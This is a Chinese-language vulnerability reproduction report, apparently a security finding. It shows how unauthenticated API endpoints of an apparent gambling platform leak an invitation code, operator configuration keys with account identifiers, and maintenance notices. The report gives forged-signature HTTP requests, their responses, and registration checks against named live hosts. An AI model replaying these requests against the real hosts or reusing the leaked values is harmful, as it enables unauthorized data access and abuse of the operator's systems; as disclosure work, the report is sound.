## 前置
- 无需任何账号/token/Cookie；仅需可离线伪造的 JS 签名（kb#510 已完整还原：HMAC-SHA256，key=SHA256("comprehensive-next-api-request:guest")，脚本 sign.py/req.py）。
- 请求需带 Origin: https://<主站域名>（仅决定下发哪个域名的邀请码，不构成校验门槛）。
- API 域名来自主站 check.json 解密出的 apiUrls（本例 32-api3.fymjgr.cc，6 节点同后端同结论）。

## 复现 1：邀请码泄露
POST /api/Rec/Initialize/GetInitializeUrlVH HTTP/1.1
Host: 32-api3.fymjgr.cc
Content-Type: application/json
Origin: https://cvj5hd.50945929.cc
Referer: https://cvj5hd.50945929.cc/
culture: zh-CN
X-Request-Sign: 1
x-ts: <当前毫秒时间戳>
x-nonce: <随机uuid>
x-signature: <HMAC-SHA256 签名，见 sign.py>

{"h5Type":4}

→ HTTP 200
{"isSuccess":true,"errorCode":10000,"data":{"correspondData":{"invitationCode":"00385085","gameSort":[]},"appResou…":"https://tujzhost.shunzhong.top","frontPageLogo":"https://cqpdapcj.xaywl.top/20011/h5/banner/images/20260831181003866.gif"}}

## 复现 2：运营配置泄露
GET /api/Rec/Initialize/CustomerServiceVH
（同签名头，Origin 同上）

→ HTTP 200
{"isSuccess":true,"data":{"customerService":"https://css-oss-aliyun-prod.oss-cn-hongkong.aliyuncs.com/mchDomainDir/96/202/202.txt,...","officiaUrl":"https://3p33.jp15akfjt.cc","discount":[{"configKeys":"M_Discount_68_NewAccount","configValues":"43g4alfa46","alias":"总代弹窗专用68/97账号"},{"configKeys":"M_Discount_68_RedEnvelope","configValues":"43g4alfa46","alias":"优惠活动的68帐号2","description":"包含「红包雨、首存100%」等活动"}],"consultBotId68":"46d9…4b63"}}

## 复现 3：维护公告泄露
POST /api/Rec/Initialize/GetPlatformMaintenanceVH {}
→ HTTP 200 {"isSuccess":true,"data":{"switch":"1","time":"01.05 01:00 ~ 01.05 17:30","message":"亲爱的用户：您好…","gamePreset":"1|2"}}

## 邀请码有效性对照
POST /api/Rec/Account/AutoRegisterByWeb {"invitationCode":"00385085","deviceId":"<uuid>"}
→ 200 {"isSuccess":false,"message":"注册失败Currency Error"}   ← 码校验通过，推进到币种校验
对照 {"invitationCode":"999999"} → "邀请码错误"

## 鉴权对照（证明白名单过宽而非公开设计）
GET  /api/Rec/Account/Balance（无 token）→ 401 空体
POST /api/Rec/Transaction/GoWithdraw（无 token）→ 404 空体
POST /api/Rec/Account/ModifyAccountForAutoRefister（无 token）→ 401 空体

## 判据
- GetInitializeUrlVH 返回 correspondData.invitationCode 即命中；前端 domainRef getter 直接取该字段做邀请注册预填。
- CustomerServiceVH 返回 discount[] 含 configKeys/configValues/alias 即命中（运营侧后台配置键与账号标识）。
- 同后端资金/账号接口 401/404 与本三接口 200 的差异证明鉴权白名单过宽。

## 失败常见原因
- 缺 Origin/Referer 头 → 400「域名信息异常」。
- x-ts 时间戳漂移 → 签名校验失败。
- 打到 SPA 主站而非 API 网关 → 路径前缀必须是 /api/Rec/...。